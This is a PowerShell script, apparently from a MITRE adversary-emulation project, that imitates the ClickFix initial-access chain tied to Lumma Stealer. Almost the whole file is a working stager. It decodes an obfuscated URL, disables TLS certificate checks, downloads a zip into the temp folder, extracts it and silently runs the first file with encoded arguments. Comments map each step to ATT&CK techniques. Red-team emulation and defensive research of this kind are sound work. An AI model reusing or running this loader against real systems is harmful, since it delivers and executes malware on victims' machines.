# PowerShell script executed as part of the ClickFix initial access chain.
# Downloads a malicious zip archive, extracts it in the user's temp directory,
# and executes the first item in the archive.
# This template will also have certain strings obfuscated
# by the packager.ps1 script.
# 
# MITRE ATT&CK techniques:
#   - T1059.001: Command and Scripting Interpreter: PowerShell
#   - T1140: Deobfuscate/Decode Files or Information
#   - T1027: Obfuscated Files or Information
#   - T1027.013: Obfuscated Files or Information: Encrypted/Encoded File
#   - T1105: Ingress Tool Transfer
#
# CTI references:
#   - https://blog.qualys.com/vulnerabilities-threat-research/2024/10/20/unmasking-lumma-stealer-analyzing-deceptive-tactics-with-fake-captcha

# Copyright 2020-2026 MITRE. Approved for public release. Document number 26-2680.
# Licensed under the Apache License, Version 2.0 (the 'License'); you may not use this file except in compliance with the License. You may obtain a copy of the License at

# http://www.apache.org/licenses/LICENSE-2.0

# Unless required by applicable law or agreed to in writing, software distributed under the License is distributed on an 'AS IS' BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied. See the License for the specific language governing permissions and limitations under the License.

# Extracts archive to the user's temp directory and executes the first element in the archive
function Extract-Exec($path_to_extract) {
    $tmp_path_ee = $env:temp;
    Expand-Archive -DestinationPath "$tmp_path_ee" -Path "$path_to_extract" -Force;
    Add-Type -Assembly System.IO.Compression.FileSystem;
    $zip_archive = [IO.Compression.ZipFile]::OpenRead($path_to_extract);
    $first_elem = ($zip_archive.entries | Sort-Object -Descending Name | select-object -First 1).Name;
    $final_elem_path = Join-Path "$tmp_path_ee" "$first_elem";
    $final_elem_arg = Decode-Helper {INSTALLER_ARG_PLACEHOLDER};
    start -non -filep $final_elem_path -argu $final_elem_arg;
}

# Helper routine to decode strings
# T1140: Deobfuscate/Decode Files or Information
function Decode-Helper($encoded_input) {
    $decoder_key = {CIPHER_KEY_PLACEHOLDER};
    $decode_result = $null;
    $encoded_input | %{
        $decode_result += [char]($_ - $decoder_key);
    }
    $decode_result
}

# Downloads the payload from the specified URL
# T1105: Ingress Tool Transfer
function Download-Payload($download_url) {
    $web_client = New-Object (Decode-Helper {ENCODED_NETWEBCLIENT_PLACEHOLDER});
    [System.Net.ServicePointManager]::ServerCertificateValidationCallback = { $true };
    return $web_client.DownloadData($download_url)
}

function main_func() {
    $tmp_path = $env:temp + '\';
    $payload_path = $tmp_path + 'tmgr.zip';
    if (Test-Path -Path "$payload_path") {
        Extract-Exec $payload_path;
    } else {
        # Download and execute payload
        $payload_data = Download-Payload (Decode-Helper {ENCODED_URL_PLACEHOLDER});
        [IO.File]::WriteAllBytes($payload_path, $payload_data);
        Extract-Exec "$payload_path";
    }
}

main_func;
